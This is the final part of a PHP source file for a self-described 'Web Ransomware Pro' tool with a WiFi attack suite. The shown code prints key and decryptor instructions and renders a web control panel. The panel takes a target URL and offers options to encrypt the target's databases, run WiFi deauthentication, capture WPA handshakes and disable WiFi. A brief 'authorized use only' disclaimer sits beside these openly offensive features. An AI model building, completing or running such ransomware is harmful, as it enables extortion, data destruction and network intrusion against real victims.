log_msg("  1. Private key: {$config['private_key_file']} (KEEP SAFE)", 'KEY');
log_msg("  2. Decryptor: {$config['web_root']}/decrypt.php", 'KEY');
log_msg("  3. Run: php decrypt.php key.pem", 'KEY');
log_msg("  4. Report saved to encrypted report", '*');
echo str_repeat("═", 60) . "\n\n";

// ====== WEB UI ======

function show_web_ui() {
    ?>
    <!DOCTYPE html>
    <html><head>
    <title>PRO RANSOMWARE + WiFi - Auth Test</title>
    <style>
    *{box-sizing:border-box;margin:0;padding:0;}
    body{background:#0a0a0a;color:#c0c0c0;font-family:'Courier New',monospace;padding:20px;}
    .container{max-width:750px;margin:20px auto;border:1px solid #333;background:#111;padding:30px;border-radius:4px;}
    h1{color:#ff0040;font-size:36px;text-shadow:0 0 20px rgba(255,0,64,.5);margin-bottom:5px;}
    .sub{color:#666;margin-bottom:25px;font-size:13px;}
    label{display:block;color:#888;margin:15px 0 5px;font-size:13px;text-transform:uppercase;letter-spacing:1px;}
    input[type=text]{width:100%;padding:14px;background:#1a1a1a;border:1px solid #333;color:#0f0;font-size:16px;font-family:monospace;}
    input[type=text]:focus{border-color:#ff0040;outline:none;}
    .feature-grid{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin:20px 0;}
    .feature-item{background:#1a1a1a;border:1px solid #222;padding:12px;display:flex;align-items:center;gap:8px;}
    .feature-item input[type=checkbox]{transform:scale(1.2);accent-color:#ff0040;}
    .feature-item label{color:#aaa;margin:0;text-transform:none;letter-spacing:0;font-size:13px;cursor:pointer;}
    .btn{width:100%;padding:16px;background:#ff0040;color:#fff;border:none;font-size:18px;font-family:monospace;cursor:pointer;letter-spacing:2px;transition:.3s;}
    .btn:hover{background:#cc0033;box-shadow:0 0 30px rgba(255,0,64,.3);}
    .stats{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;margin:20px 0;text-align:center;}
    .stat{border:1px solid #222;padding:15px;}
    .stat-num{color:#0f0;font-size:28px;font-weight:bold;}
    .stat-label{color:#555;font-size:11px;text-transform:uppercase;letter-spacing:1px;}
    .tag{display:inline-block;background:#ff0040;color:#fff;padding:2px 8px;font-size:10px;border-radius:2px;margin-left:5px;}
    </style></head><body>
    <div class="container">
    <h1>🔓 WEB RANSOMWARE PRO</h1>
    <div class="sub">+ WiFi Attack Suite — Authorized Penetration Testing Tool</div>
    
    <div class="stats">
    <div class="stat"><div class="stat-num">256</div><div class="stat-label">AES</div></div>
    <div class="stat"><div class="stat-num">4096</div><div class="stat-label">RSA</div></div>
    <div class="stat"><div class="stat-num">📡</div><div class="stat-label">WiFi</div></div>
    </div>
    
    <form method="POST">
    <label>Target URL <span class="tag">Required</span></label>
    <input type="text" name="url" placeholder="https://target-website.com" required>
    
    <div class="feature-grid">
    <div class="feature-item"><input type="checkbox" name="no_db" id="no_db" checked><label for="no_db">🗄️ Encrypt Databases</label></div>
    <div class="feature-item"><input type="checkbox" name="deauth" id="deauth"><label for="deauth">📡 WiFi Deauth Attack</label></div>
    <div class="feature-item"><input type="checkbox" name="handshake" id="handshake"><label for="handshake">🔑 Capture WPA Handshake</label></div>
    <div class="feature-item"><input type="checkbox" name="no_wifi" id="no_wifi"><label for="no_wifi">⛔ Disable WiFi Module</label></div>
    </div>
    
    <label>WiFi Interface (optional - auto detect)</label>
    <input type="text" name="interface" placeholder="wlan0 (leave blank for auto)">
    
    <br><br>
    <input type="submit" value="▶ EXECUTE OPERATION" class="btn">
    </form>
    
    <div style="margin-top:25px;padding:15px;background:#0d0d0d;border-left:3px solid #ff0040;font-size:12px;color:#666;">
    <b style="color:#888;">AUTHORIZED USE ONLY</b> — This tool is for authorized penetration testing.<br>
    Generates RSA-4096 keypair. Private key stays on YOUR machine. Target never sees it.
    </div>
    </div></body></html>
    <?php
}
?>
